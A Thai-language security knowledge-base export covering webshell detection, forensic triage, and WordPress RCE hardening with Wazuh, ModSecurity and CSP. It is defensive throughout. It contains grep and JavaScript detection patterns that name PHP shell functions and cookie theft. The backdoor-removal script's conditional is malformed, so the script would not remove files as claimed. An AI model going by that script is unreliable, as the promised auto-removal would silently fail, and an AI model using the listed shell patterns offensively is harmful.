    [ -d "$dir" ] && grep -rnE "upload_progress_.*(<\?php|<\?=|eval\(|system\(|shell_exec\(|passthru\()" "$dir" 2>/dev/null | tee -a "$REPORT_FILE"
done

echo -e "\n[2] ไฟล์ PHP ที่ถูกสร้างหรือแก้ไขใหม่ในรอบ 14 วันล่าสุด:" | tee -a "$REPORT_FILE"
[ -d "$WEB_ROOT" ] && find "$WEB_ROOT" -type f -iregex '.*\.\(php[0-9]?\|phtml\|phar\)' -mtime -14 -ls | tee -a "$REPORT_FILE"

echo -e "\n[3] สแกนรูปแบบ Web Shell ยอดนิยมใน Web Root:" | tee -a "$REPORT_FILE"
[ -d "$WEB_ROOT" ] && grep -rnE "(eval|assert|passthru|shell_exec|system|popen|proc_open)\s*\(\s*(\\\$_(GET|POST|REQUEST|COOKIE)|base64_decode)" "$WEB_ROOT" 2>/dev/null | tee -a "$REPORT_FILE"

echo -e "\n[4] ตรวจสอบ Web Access Log (ค้นหา sess_ / Wrapper และ Top 5 POST IPs):" | tee -a "$REPORT_FILE"
for log in /var/log/nginx/*access*.log /var/log/apache2/*access*.log /var/log/httpd/*access*log; do
    if [ -f "$log" ]; then
        echo "--- $log ---" | tee -a "$REPORT_FILE"
        grep -Ei "(sess_|php://filter|phar://)" "$log" 2>/dev/null | tail -n 20 | tee -a "$REPORT_FILE"
        awk '$6 ~ /"POST/ {print $1}' "$log" 2>/dev/null | sort | uniq -c | sort -nr | head -n 5 | tee -a "$REPORT_FILE"
    fi
done
```

---

## 4. ขั้นตอนกักกันเซิร์ฟเวอร์ Linux โดยไม่ทำลายหลักฐาน & สคริปต์ `collect_php_forensics.sh`

> 🛑 **ห้ามรีบูตเครื่องและห้ามลบไฟล์ Web Shell ทิ้งทันที!** (หากรันใน Docker ให้ใช้ **`docker pause <container>`** แทน `stop`/`rm` เพื่อแช่แข็งหน่วยความจำไว้ก่อน)

### 4.1 กักกันเครือข่ายด้วย `iptables` (คงท่อ SSH ของแอดมินไว้ แต่ตัด C2 ขาออกทั้งหมด)
```bash
ADMIN_IP="<YOUR_ADMIN_IP>"
iptables -I INPUT 1 -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -I OUTPUT 1 -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -I INPUT 2 -s "$ADMIN_IP" -p tcp --dport 22 -j ACCEPT
iptables -A INPUT -p tcp -m multiport --dports 80,443 -j DROP
iptables -P OUTPUT DROP
```

### 4.2 สคริปต์รวบรวมหลักฐานอัตโนมัติพร้อม Chain of Custody (`collect_php_forensics.sh`)
```bash
#!/bin/bash
set -u
[ "$EUID" -ne 0 ] && { echo "[ERROR] กรุณารันด้วยสิทธิ์ root (sudo)"; exit 1; }

WEB_ROOT="${1:-/var/www/html}"
SUSPECT_FILE="${2:-}"
HOSTNAME_STR=$(hostname -s 2>/dev/null || echo "unknown-host")
TIMESTAMP=$(date -u +"%Y%m%d_%H%M%SZ")
EVIDENCE_DIR="/root/triage_${HOSTNAME_STR}_${TIMESTAMP}"
ARCHIVE_PATH="${EVIDENCE_DIR}.tar.gz"

mkdir -p "${EVIDENCE_DIR}"/{volatile,php_artifacts,filesystem,persistence,logs}
chmod 700 "${EVIDENCE_DIR}"

# 1. Volatile Data (Network, Processes, Open Files)
ss -tunap > "${EVIDENCE_DIR}/volatile/ss_connections.txt" 2>/dev/null
lsof -i -n -P > "${EVIDENCE_DIR}/volatile/lsof_network.txt" 2>/dev/null
ps auxf > "${EVIDENCE_DIR}/volatile/ps_tree.txt" 2>/dev/null
lsof -c php -c php-fpm -c nginx -c apache2 -c httpd > "${EVIDENCE_DIR}/volatile/web_open_files.txt" 2>/dev/null

# 2. สำรองไฟล์ PHP Session ทันทีก่อนโดน Garbage Collection ลบ!
tar -pzcf "${EVIDENCE_DIR}/php_artifacts/etc_php_configs.tar.gz" /etc/php* 2>/dev/null
tar -pzcf "${EVIDENCE_DIR}/php_artifacts/php_sessions_preserved.tar.gz" /var/lib/php/sessions /var/lib/php/session /tmp/sess_* 2>/dev/null

# 3. เก็บตัวอย่าง Web Shell (คง MACB Timestamp เดิมด้วย cp -a) + PHP hooks (.htaccess / auto_prepend_file)
if [ -n "${SUSPECT_FILE}" ] && [ -f "${SUSPECT_FILE}" ]; then
    stat "${SUSPECT_FILE}" > "${EVIDENCE_DIR}/filesystem/suspect_file_stat.txt"
    sha256sum "${SUSPECT_FILE}" > "${EVIDENCE_DIR}/filesystem/suspect_file_sha256.txt"
    cp -a "${SUSPECT_FILE}" "${EVIDENCE_DIR}/filesystem/suspect_webshell.sample"
fi
grep -rnE "(auto_prepend_file|auto_append_file|php_value)" /etc/php/ "${WEB_ROOT}" > "${EVIDENCE_DIR}/filesystem/php_config_hooks.txt" 2>/dev/null

# 4. Persistence (Crontabs, systemd timers, SSH authorized_keys) & System/Web Logs
tar -pzcf "${EVIDENCE_DIR}/persistence/cron_systemd.tar.gz" /etc/crontab /etc/cron.* /etc/systemd/system/ 2>/dev/null
find /root /home /var/www -name "authorized_keys*" -exec head -n 200 {} + > "${EVIDENCE_DIR}/persistence/ssh_authorized_keys.txt" 2>/dev/null
tar -pzcf "${EVIDENCE_DIR}/logs/collected_logs.tar.gz" /var/log/nginx /var/log/apache2 /var/log/httpd /var/log/auth.log* /var/log/secure* /var/log/syslog* 2>/dev/null

# 5. คำนวณ SHA-256 Manifest และแพ็กก้อนหลักฐาน
find "${EVIDENCE_DIR}" -type f ! -name "SHA256SUMS.txt" -exec sha256sum {} + > "${EVIDENCE_DIR}/SHA256SUMS.txt"
tar -pzcf "${ARCHIVE_PATH}" -C /root "triage_${HOSTNAME_STR}_${TIMESTAMP}"
chmod 600 "${ARCHIVE_PATH}"
echo "Archive: ${ARCHIVE_PATH} | SHA-256: $(sha256sum "${ARCHIVE_PATH}" | awk '{print $1}')"
```

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/ช่องโหว่วิกฤต WordPress RCE (CVE-2026-115252 & CVE-2026-119977) - Nginx-Apache, Wazuh FIM Auto-Remove & ModSecurity CI.md | Tags: active-response, apache, cve-2026-115252, cve-2026-119977, modsecurity, nginx, race-condition, rce, toctou, waf-testing, wazuh-fim, wordpress | โยงถึง: "* && "$file_path" == *"]

# 🌐 ช่องโหว่วิกฤต WordPress RCE (`CVE-2026-115252` & `CVE-2026-119977`): `Nginx`/`Apache`, `Wazuh FIM Auto-Remove` & `ModSecurity CI`

> **แหล่งอ้างอิงข่าวกรอง:** รายงานแจ้งเตือนภัยช่องโหว่วิกฤตบน WordPress เดือนพฤศจิกายน 2569 (อ้างอิงนักวิจัย Picus Security และ The Hacker News *"Installing Fix for Exploited WordPress Vulnerability"*) ซึ่งสะท้อนจุดอ่อนสำคัญที่ทำให้การรออัปเดตแพตช์เพียงอย่างเดียวไม่เพียงพอ และต้องทำ **Infrastructure & Layer-7 Virtual Patching**

---

## 1. วิเคราะห์เจาะลึก 2 ช่องโหว่วิกฤตระดับ Unauthenticated RCE

### 1.1 `CVE-2026-115252` — Unauthenticated RCE ในปลั๊กอิน `Confection WordPress Cable`
- **ระดับความรุนแรง:** `Critical` (**CVSS 3.1: 10.0 / 10**) | **เวอร์ชันที่ได้รับผลกระทบ:** `0.4.0 – 0.4.7` (ยังไม่มีแพตช์แก้ไขในวันแจ้งเตือน 9 พ.ย. 2026)
- **สาเหตุเชิงเทคนิค:** โค้ดของปลั๊กอินขาดการตรวจสอบสิทธิ์ (`Capability Check`) และไม่มีการตรวจ `Nonce` ก่อนบันทึกการตั้งค่า อีกทั้งยังนำข้อมูลจากการตั้งค่าไปเขียนลงในไฟล์ `.php` โดยไม่กรองข้อมูล ทำให้ผู้โจมตีจากระยะไกลที่ไม่ต้องล็อกอินสามารถส่งโค้ด PHP อันตราย (Web Shell ที่อาจทำ Obfuscation หลบ WAF ทั่วไป) ลงบนเซิร์ฟเวอร์และสั่งรันได้ทันที
- **แนวทางรับมือเร่งด่วน:** ปิดใช้งานปลั๊กอิน `Confection WordPress Cable` ชั่วคราวทันที ตรวจสอบไฟล์ `.php` แปลกปลอมใน `/wp-content/plugins/confection-wordpress-cable/` ล็อกสิทธิ์ Write ของ `www-data` และหมุนเปลี่ยน (`Rotate`) Database Credentials / Secrets หากพบร่องรอยถูกเจาะ

### 1.2 `CVE-2026-119977` — TOCTOU Race Condition RCE ระหว่างกระบวนการอัปเดตระบบ
- **ระดับความรุนแรง:** สูงมาก (กระทบเว็บไซต์ WordPress ที่ครอบคลุมกว่า 40% บนอินเทอร์เน็ตหากไม่ได้บล็อกโฟลเดอร์อัปเกรด)
- **กลไกช่องโหว่ (`Time-of-Check to Time-of-Use - TOCTOU`):** ขณะผู้ดูแลระบบกำลังกดอัปเดตปลั๊กอินหรือแพตช์ WordPress ระบบจะแตกไฟล์ Installer `.zip` ลงในโฟลเดอร์ชั่วคราว `wp-content/upgrade/[plugin-name]-[version]/` ซึ่งคาดเดาชื่อได้จากข้อมูลสาธารณะบน WordPress.org หากโฟลเดอร์นี้เปิดให้เข้าถึงผ่านเว็บได้ ผู้โจมตีสามารถยิง HTTP Request ตรงไปยังไฟล์ `.php` ในเสี้ยววินาทีที่ไฟล์เพิ่งถูก Extract แต่ยังไม่ถูกลบ เพื่อรันโค้ดฝัง Webshell หรือขโมยข้อมูลจาก `wp-config.php`
- **สถาปัตยกรรมแก้ปัญหาที่ต้นตอ (Enterprise DevSecOps):**
  1. บล็อกการเข้าถึงและรัน PHP ในโฟลเดอร์เสี่ยงระดับ Web Server (`NGINX` / `Apache`) — ไม่กระทบการอัปเดตของ WordPress เพราะระบบจัดการไฟล์ผ่าน Local File System โดยตรง
  2. สำหรับระบบระดับองค์กร ให้ปิดการอัปเดตผ่านหน้าเว็บ (`define('DISALLOW_FILE_MODS', true);` ใน `wp-config.php`) แล้วจัดการอัปเดตและสแกนผ่าน **CI/CD Pipeline** สร้างเป็น Immutable Docker Container Image ไป Deploy แทน (ตัดความเสี่ยง TOCTOU บน Production 100%)

---

## 2. การทำ Web Server Baseline Hardening บน `NGINX` และ `Apache`

### 2.1 NGINX Configuration (`Server Block`)
นำโค้ดนี้ไปวางในบล็อก `server { ... }` (เช่น `/etc/nginx/sites-available/yourdomain.com`) **โดยวางไว้เหนือบล็อก `location ~ \.php$`** ที่ประมวลผล PHP หลัก:

```nginx
# 1. บล็อกการเข้าถึงโฟลเดอร์ชั่วคราวระหว่างอัปเดตจากภายนอกโดยเด็ดขาด (สกัด CVE-2026-119977)
location ^~ /wp-content/upgrade/ {
    deny all;
    return 403;
}

# 2. บล็อกการรันไฟล์ PHP ในโฟลเดอร์เก็บไฟล์อัปโหลด ไฟล์แคช และโฟลเดอร์อัปเดตชั่วคราว
location ~* ^/wp-content/(uploads|upgrade|cache)/.*\.php$ {
    deny all;
    access_log off;
    log_not_found off;
}

# 3. บล็อกการรันไฟล์ PHP ใน wp-includes (ยกเว้น wp-tinymce.php ที่ระบบจำเป็นต้องใช้)
location ~* ^/wp-includes/.*\.php$ {
    if ($uri !~ "^/wp-includes/js/tinymce/wp-tinymce\.php$") {
        deny all;
    }
    access_log off;
    log_not_found off;
}

# 4. บล็อกการเข้าถึงไฟล์ซ่อน (Hidden files/directories) เช่น .git, .env, .htaccess
location ~ /\. {
    deny all;
    access_log off;
    log_not_found off;
}

# 5. บล็อกการเข้าถึงไฟล์ข้อมูลสำคัญที่อาจหลุดไปอยู่บน Document Root
location ~* \.(log|sql|bak|conf|ini|sh)$ {
    deny all;
    access_log off;
    log_not_found off;
}
```
- **ทดสอบและเปิดใช้งาน:** รัน `nginx -t` เมื่อขึ้น `syntax is ok` ให้รัน `sudo systemctl reload nginx` แล้วทดสอบเข้า `https://your-domain.com/wp-content/upgrade/` ต้องได้ `403 Forbidden`

### 2.2 Apache Configuration (`VirtualHost` และ `.htaccess`)

#### ก. ระดับ `<VirtualHost>` (ประสิทธิภาพสูงสุด)
```apache
# บล็อกการรันไฟล์ PHP ในโฟลเดอร์ที่มีความเสี่ยงผ่าน Regular Expression
<LocationMatch "(?i)^/wp-content/(uploads|upgrade|cache)/.*\.php$">
    Require all denied
</LocationMatch>

# บล็อกการรันไฟล์ PHP ใน wp-includes ยกเว้น wp-tinymce.php
<LocationMatch "(?i)^/wp-includes/.*\.php$">
    <If "%{REQUEST_URI} != '/wp-includes/js/tinymce/wp-tinymce.php'">
        Require all denied
    </If>
</LocationMatch>

# ป้องกันการเข้าถึงไฟล์ซ่อน (เช่น .git, .env)
<LocationMatch "(?i)(^|/)\.">
    Require all denied
</LocationMatch>

# ป้องกันการเข้าถึงไฟล์ Backup, Log, Config และ SQL
<LocationMatch "(?i)\.(log|sql|bak|conf|ini|sh)$">
    Require all denied
</LocationMatch>
```
- **ทดสอบและเปิดใช้งาน:** รัน `apachectl configtest` แล้วตามด้วย `sudo systemctl reload apache2` (หรือ `httpd`)

#### ข. ระดับ `.htaccess` (กรณีใช้ Shared Hosting — วางไว้บนสุดของไฟล์ที่ Root ของ WordPress)
```apache
# Block direct external access to WordPress upgrade temporary directory
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteRule ^wp-content/upgrade/ - [F,L]
</IfModule>
```

---

## 3. ระบบเฝ้าระวัง `Wazuh Real-Time FIM` + `Active Response` บล็อก IP & ลบ Webshell อัตโนมัติ

### 3.1 ตั้งค่า Real-Time FIM (`<syscheck>`) บนเครื่อง Web Server (`Wazuh Agent`)
แก้ไขไฟล์ `/var/ossec/etc/ossec.conf` บน Web Server เพิ่มในบล็อก `<syscheck>`:

```xml
<!-- เปิดใช้งาน Real-time FIM และเก็บ Diff การแก้ไขโค้ดสำหรับไฟล์ตั้งค่าสำคัญ -->
<directories realtime="yes" report_changes="yes">/var/www/html/wp-config.php</directories>
<directories realtime="yes" report_changes="yes">/var/www/html/.htaccess</directories>

<!-- ตรวจจับการฝัง Backdoor ในโฟลเดอร์ Plugins และ Themes แบบ Real-time -->
<directories realtime="yes" report_changes="yes">/var/www/html/wp-content/plugins</directories>
<directories realtime="yes" report_changes="yes">/var/www/html/wp-content/themes</directories>

<!-- ตรวจจับเฉพาะการสร้างไฟล์สคริปต์ (.php, .sh, .py) ในโฟลเดอร์ Uploads เพื่อลด Alert ขยะจากรูปภาพ -->
<directories realtime="yes" restrict="\.php$|\.sh$|\.py$">/var/www/html/wp-content/uploads</directories>

<!-- มอนิเตอร์โฟลเดอร์ Core ของระบบ -->
<directories realtime="yes">/var/www/html/wp-admin</directories>
<directories realtime="yes">/var/www/html/wp-includes</directories>

<!-- ยกเว้น (Ignore) โฟลเดอร์ชั่วคราวเพื่อป้องกัน Alert ขยะตามการทำงานปกติ -->
<ignore>/var/www/html/wp-content/cache</ignore>
<ignore>/var/www/html/wp-content/upgrade</ignore>
```

### 3.2 สร้าง Custom Correlation Rules บน `Wazuh Manager` (`/var/ossec/etc/rules/local_rules.xml`)
เนื่องจาก Event ของ FIM ไม่มีฟิลด์ `<srcip>` ของแฮกเกอร์ (เห็นเพียง `www-data`/`php-fpm`) จึงต้องสร้าง 2 กฎคู่กัน: **Rule `100050`** สำหรับสั่งลบไฟล์แบ็คดอร์ทันทีที่ FIM ตรวจพบ และ **Rule `100051`** ดักจับจาก Web Access Log เพื่อสั่ง `firewall-drop` บล็อก IP ผู้โจมตีทันทีที่เรียกใช้งานแบ็คดอร์:

```xml
<group name="wordpress,fim,">
  <!-- Rule 1: FIM ตรวจพบการสร้างไฟล์ PHP ในโฟลเดอร์ต้องห้าม -->
  <rule id="100050" level="10">
    <if_group>syscheck</if_group>
    <match>/wp-content/uploads/|/wp-content/plugins/</match>
    <match>\.php$</match>
    <description>WordPress: Detected suspicious PHP file creation via FIM</description>
  </rule>

  <!-- Rule 2: Web Log ตรวจพบการเข้าถึงไฟล์ PHP ในโฟลเดอร์เหล่านั้น (มี srcip) -->
  <rule id="100051" level="12">
    <if_group>web|nginx|apache</if_group>
    <regex>GET /wp-content/uploads/.*\.php|POST /wp-content/uploads/.*\.php</regex>
    <description>WordPress: Attacker accessed backdoor PHP file</description>
  </rule>
</group>
```
- *Verification:* ทดสอบด้วย `/var/ossec/bin/wazuh-logtest`

### 3.3 สร้างสคริปต์ Custom Active Response ลบไฟล์แบ็คดอร์อัตโนมัติบน `Wazuh Agent`
ติดตั้ง `jq` (`sudo apt install jq`) บนเครื่อง Web Server แล้วสร้างไฟล์ `/var/ossec/active-response/bin/remove-backdoor.sh`:

```bash
#!/bin/bash

# อ่าน JSON Payload ที่ Manager ส่งมาให้ทาง Standard Input
read INPUT_JSON

# ใช้ jq ดึงค่า Path ของไฟล์จาก Field .parameters.alert.syscheck.path
FILE_PATH=$(echo "$INPUT_JSON" | jq -r .parameters.alert.syscheck.path)

# ตรวจสอบว่ามีค่า FILE_PATH, ไฟล์มีอยู่จริง, อยู่ในโฟลเดอร์ wp-content และเป็นไฟล์ .php
# (ป้องกันการเผลอลบไฟล์ระบบ OS หาก Payload ผิดพลาด)
if [ -n "$FILE_PATH" ] && [ -f "$FILE_PATH" ]; then
    if "$FILE_PATH" == *"/wp-content/"* && "$FILE_PATH" == *".php"; then
        rm -f "$FILE_PATH"
        # บันทึก Log การทำงานของ Active Response
        echo "$(date '+%Y-%m-%d %H:%M:%S') - Active Response: Removed backdoor -> $FILE_PATH" >> /var/ossec/logs/active-responses.log
    fi
fi
```

ตั้งค่าสิทธิ์สคริปต์บน `Wazuh Agent`:
```bash
sudo chmod 750 /var/ossec/active-response/bin/remove-backdoor.sh
sudo chown root:wazuh /var/ossec/active-response/bin/remove-backdoor.sh
ls -l /var/ossec/active-response/bin/remove-backdoor.sh  # ต้องได้ -rwxr-x--- root:wazuh
```

### 3.4 ผูก Active Response ทั้ง 2 ตัวบน `Wazuh Manager` (`/var/ossec/etc/ossec.conf`)
```xml
<!-- 1. ประกาศ Command สำหรับบล็อก IP และลบไฟล์ Backdoor -->
<command>
  <name>firewall-drop</name>
  <executable>firewall-drop</executable>
  <timeout_allowed>yes</timeout_allowed>
</command>

<command>
  <name>remove-backdoor-cmd</name>
  <executable>remove-backdoor.sh</executable>
  <timeout_allowed>no</timeout_allowed>
</command>

<!-- 2. ผูก Active Response ลบไฟล์ทันทีเมื่อเกิด Rule 100050 (FIM พบไฟล์ PHP) -->
<active-response>
  <command>remove-backdoor-cmd</command>
  <location>local</location>
  <rules_id>100050</rules_id>
</active-response>

<!-- 3. ผูก Active Response บล็อก IP นาน 24 ชั่วโมง (86400 วินาที) เมื่อเกิด Rule 100051 -->
<active-response>
  <command>firewall-drop</command>
  <location>local</location>
  <rules_id>100051</rules_id>
  <timeout>86400</timeout>
</active-response>
```

ตรวจสอบความถูกต้องของ XML และรีสตาร์ทเซอร์วิสทั้งสองฝั่ง:
```bash
xmllint --noout /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-manager   # บนเครื่อง Wazuh Manager
sudo systemctl restart wazuh-agent     # บนเครื่อง Web Server
```
- *Verification:* ทดลองวางไฟล์ `test-shell.php` ใน `/wp-content/uploads/` จะพบว่าไฟล์ถูกลบหายไปอัตโนมัติ และมีบันทึกใน `cat /var/ossec/logs/active-responses.log`

---

## 4. กฎ `ModSecurity WAF` ดักจับระดับ Layer 7 & ระบบทดสอบอัตโนมัติใน CI/CD

### 4.1 Custom ModSecurity Rule (`id:9001122`)
เพิ่มลงใน `/etc/modsecurity/modsecurity_custom_rules.conf` แล้วรีสตาร์ท Web Server:

```apache
# ------------------------------------------------------------------------
# Block direct PHP execution in restricted WordPress directories
# ------------------------------------------------------------------------
SecRule REQUEST_FILENAME "@rx ^/wp-content/(?:upgrade|uploads|cache)/.*\.php$" \
    "id:9001122,\
    phase:1,\
    t:none,t:lowercase,t:normalizePath,\
    deny,\
    status:403,\
    log,\
    msg:'Critical: Attempted to execute PHP file in restricted WordPress directory',\
    severity:'CRITICAL',\
    tag:'application-multi',\
    tag:'language-php',\
    tag:'platform-wordpress',\
    tag:'attack-rce'"
```
- **`phase:1`:** ตัดจบตั้งแต่ได้รับ Request Headers โดยไม่ต้องรอโหลด Request Body (ทดสอบได้ทันทีโดยไม่ต้องมีไฟล์ `.php` จริงบนเซิร์ฟเวอร์)
- **`t:none,t:lowercase,t:normalizePath`:** ป้องกันเทคนิค Evasion แบบผสมตัวพิมพ์เล็ก-ใหญ่ หรือทำ Directory Traversal (`/wp-content/uploads/../upgrade/malicious.php`)

### 4.2 สคริปต์ Bash ทดสอบหลายเส้นทางและตรวจยืนยันจาก Audit Log
```bash
#!/bin/bash
DOMAIN="https://your-domain.com"

PATHS=(
    "/wp-content/upgrade/test.php"       # ควรถูกบล็อก (403)
    "/wp-content/uploads/shell.php"      # ควรถูกบล็อก (403)
    "/wp-content/cache/malicious.php"    # ควรถูกบล็อก (403)
    "/wp-content/plugins/safe-file.php"  # ไม่ควรถูกบล็อกตามกฎนี้ (อาจจะตอบ 404 Not Found)
)

echo "Starting ModSecurity Rule Test..."
echo "-----------------------------------"

for path in "${PATHS[@]}"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$DOMAIN$path")
    if [ "$STATUS" -eq 403 ]; then
        echo "[✅ BLOCKED] $path (Status: 403)"
    else
        echo "[❌ ALLOWED] $path (Status: $STATUS)"
    fi
done
```
ยืนยันว่า `403` มาจากกฎ WAF จริง (ไม่ใช่ File Permissions ของ OS):
```bash
tail -f /var/log/modsec_audit.log | grep "9001122"
```

### 4.3 สคริปต์ Python ทดสอบ WAF อัตโนมัติพร้อมออกรายงาน CSV (`waf_test.py`)

```python
import os
import sys
import csv
import time
import requests
from urllib.parse import urljoin

# ---------------------------------------------------------
# การตั้งค่า (รองรับการรับค่า TARGET_URL จาก CI/CD Environment Variable)
# ---------------------------------------------------------
BASE_URL = os.getenv("TARGET_URL", "https://your-domain.com")
REPORT_FILE = "waf_test_report.csv"

TEST_CASES = [
    {"id": 1, "type": "PHP Execution", "path": "/wp-content/upgrade/shell.php", "expected_status": 403},
    {"id": 2, "type": "PHP Execution", "path": "/wp-content/uploads/malicious.php", "expected_status": 403},
    {"id": 3, "type": "PHP Execution", "path": "/wp-content/cache/test.php", "expected_status": 403},
    {"id": 4, "type": "Directory Traversal", "path": "/wp-content/uploads/../upgrade/bypass.php", "expected_status": 403},
    {"id": 5, "type": "Normal Traffic", "path": "/", "expected_status": 200},
    {"id": 6, "type": "Safe File", "path": "/wp-includes/js/jquery/jquery.min.js", "expected_status": 200}
]

def run_tests():
    print(f"Starting WAF Automated Tests for: {BASE_URL}")
    print("-" * 50)

    results = []
    headers = {
        "User-Agent": "WAF-Auto-Tester/1.0",
        "Accept": "*/*"
    }

    passed_count = 0
    failed_count = 0

    for case in TEST_CASES:
        target_url = urljoin(BASE_URL, case["path"])
        expected = case["expected_status"]

        try:
            response = requests.get(target_url, headers=headers, timeout=10)
            actual_status = response.status_code

            if expected == 403:
                is_pass = (actual_status == 403)
            else:
                is_pass = (actual_status != 403)

            result_status = "PASS" if is_pass else "FAIL"
            if is_pass:
                passed_count += 1
            else:
                failed_count += 1

            print(f"[{result_status}] Test ID: {case['id']} | Expected: {expected} | Actual: {actual_status} | Path: {case['path']}")

            results.append({
                "Test ID": case["id"],
                "Attack Type": case["type"],
                "Target URL": target_url,
                "Expected Status": expected,
                "Actual Status": actual_status,
                "Result": result_status
            })

        except requests.exceptions.RequestException as e:
            print(f"[ERROR] Test ID: {case['id']} | Connection Failed: {e}")
            results.append({
                "Test ID": case["id"],
                "Attack Type": case["type"],
                "Target URL": target_url,
                "Expected Status": expected,
                "Actual Status": "ERROR",
                "Result": "ERROR"
            })
            failed_count += 1

        time.sleep(0.5)

    print("-" * 50)
    print(f"Summary: {len(TEST_CASES)} Tests | Passed: {passed_count} | Failed: {failed_count}")
    return results, failed_count

def export_to_csv(results, filename):
    if not results:
        return
    keys = results[0].keys()
    with open(filename, 'w', newline='', encoding='utf-8') as output_file:
        dict_writer = csv.DictWriter(output_file, fieldnames=keys)
        dict_writer.writeheader()
        dict_writer.writerows(results)
    print(f"Report saved to {filename}")

if __name__ == "__main__":
    test_results, failures = run_tests()
    export_to_csv(test_results, REPORT_FILE)
    if failures > 0:
        sys.exit(1)  # บังคับให้ CI/CD Pipeline ขึ้น Failed ทันทีหากมีกฎ WAF รั่ว
```

### 4.4 การผูก `waf_test.py` เข้ากับ `GitHub Actions` และ `GitLab CI/CD`

#### ก. GitHub Actions (`.github/workflows/waf-test.yml`)
```yaml
name: Automated WAF Security Test

on:
  push:
    branches: [ "main" ]
  pull_request:
    branches: [ "main" ]

jobs:
  test-waf:
    runs-on: ubuntu-latest

    steps:
      - name: Checkout Code
        uses: actions/checkout@v4

      - name: Set up Python
        uses: actions/setup-python@v5
        with:
          python-version: '3.10'

      - name: Install Dependencies
        run: |
          python -m pip install --upgrade pip
          pip install requests

      - name: Run WAF Test Script
        env:
          TARGET_URL: "https://your-staging-environment.com"
        run: python waf_test.py

      - name: Upload Test Report
        if: always()
        uses: actions/upload-artifact@v4
        with:
          name: waf-test-report
          path: waf_test_report.csv
```

#### ข. GitLab CI/CD (`.gitlab-ci.yml`)
```yaml
stages:
  - security-test

waf_automated_test:
  stage: security-test
  image: python:3.10-slim
  before_script:
    - pip install requests
  script:
    - echo "Running WAF Security Tests..."
    - python waf_test.py
  artifacts:
    paths:
      - waf_test_report.csv
    expire_in: 1 week
    when: always
  only:
    - main
```

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/สถาปัตยกรรมป้องกันสคริปต์ฝั่ง Client - Strict CSP, DOM Integrity Monitor, FastAPI Collector & Wazuh-Elastic.md | Tags: client-side-security, csp, elastic-siem, fastapi, javascript, magecart, pci-dss, wazuh | โยงถึง: แคมเปญ optimjack (cve-2026-132224 บน optimizely) - crypto clipper, card skimmer, ios exploit & กฎ siem]

# 🛡️ สถาปัตยกรรมป้องกันสคริปต์ฝั่ง Client (Magecart / OPTIMJACK): Strict CSP, DOM Monitor, FastAPI Collector & Wazuh/Elastic

> 🔗 **เชื่อมโยงกรณีศึกษาแคมเปญโจมตีจริง:** แคมเปญ OPTIMJACK (CVE-2026-132224 บน Optimizely) - Crypto Clipper, Card Skimmer, iOS Exploit & กฎ SIEM

---

## 1. โครงสร้าง Strict Content Security Policy (CSP) ระดับ Production บน Nginx / Edge

ยกเลิก `'unsafe-inline'` และ **`'unsafe-eval'`** เพื่อทำลายกลไก Inline Fallback (`eval()`, `atob()`) และล็อก `connect-src` / `frame-src` เพื่อสกัดการขโมยข้อมูลบัตรเครดิตและคุกกี้ *(แนะนำเริ่มด้วย `Content-Security-Policy-Report-Only` 7–14 วันก่อนสลับเป็น Enforce)*:

```nginx
# สร้าง Cryptographic Nonce แบบสุ่มใหม่ทุก Request ($csp_nonce)
add_header Content-Security-Policy "
    default-src 'self';
    script-src 'self' 'nonce-$csp_nonce' 'strict-dynamic' https://cdn.optimizely.com https://www.googletagmanager.com;
    connect-src 'self' https://logx.optimizely.com https://api.stripe.com https://checkoutshopper-live.adyen.com https://www.google-analytics.com;
    frame-src 'self' https://js.stripe.com https://checkoutshopper-live.adyen.com;
    img-src 'self' data: https:;
    style-src 'self' 'nonce-$csp_nonce';
    font-src 'self' https://fonts.gstatic.com;
    object-src 'none';
    base-uri 'self';
    form-action 'self';
    frame-ancestors 'none';
    upgrade-insecure-requests;
    report-uri /api/v1/security/csp-report;
    report-to csp-endpoint;
" always;
```

---

## 2. สคริปต์เฝ้าระวังการแก้ไข DOM แบบเรียลไทม์ (`client-integrity-monitor.js`)

ฝังเป็น **สคริปต์ตัวแรกสุดใน `<head>`** พร้อมกำกับ `nonce` ของ CSP เพื่อผสาน `PerformanceObserver` (จับการยิงข้อมูลออกนอกโดเมน) และ `MutationObserver` (จับการแทรก `<script>`, `<iframe>`, ช่องกรอกบัตรปลอม และการแก้ `<form action>`):

```javascript
(() => {
  'use strict';

  const CONFIG = Object.freeze({
    reportEndpoint: '/api/v1/security/client-telemetry',
    maxAlertsPerPage: 20,
    allowedScriptHosts: new Set([window.location.hostname, 'cdn.optimizely.com', 'www.googletagmanager.com']),
    allowedConnectHosts: new Set([window.location.hostname, 'logx.optimizely.com', 'api.stripe.com', 'checkoutshopper-live.adyen.com']),
    allowedFrameHosts: new Set([window.location.hostname, 'js.stripe.com', 'checkoutshopper-live.adyen.com']),
    suspiciousPatterns: [/atob\s*\(/i, /eval\s*\(/i, /new\s+Function\s*\(/i, /document\.cookie/i, /navigator\.clipboard/i, /html2canvas/i]
  });

  const seenAlerts = new Set();
  let alertCount = 0;

  function sendTelemetry(eventType, severity, details) {
    if (alertCount >= CONFIG.maxAlertsPerPage) return;
    const fingerprint = `${eventType}:${details.target || ''}:${details.uri || ''}`;
    if (seenAlerts.has(fingerprint)) return;
    seenAlerts.add(fingerprint);
    alertCount++;

    const payload = JSON.stringify({
      timestamp: new Date().toISOString(),
      event_type: eventType,
      severity: severity,
      page_url: window.location.href,
      user_agent: navigator.userAgent,
      details: details
    });

    if (navigator.sendBeacon) {
      navigator.sendBeacon(CONFIG.reportEndpoint, new Blob([payload], { type: 'application/json' }));
    } else {
      fetch(CONFIG.reportEndpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: payload, keepalive: true }).catch(() => {});
    }
  }

  function evaluateUrl(rawUrl, allowedSet) {
    if (!rawUrl) return { valid: true };
    try {
      const parsed = new URL(rawUrl, window.location.origin);
      if (parsed.protocol === 'data:' || parsed.protocol === 'blob:') {
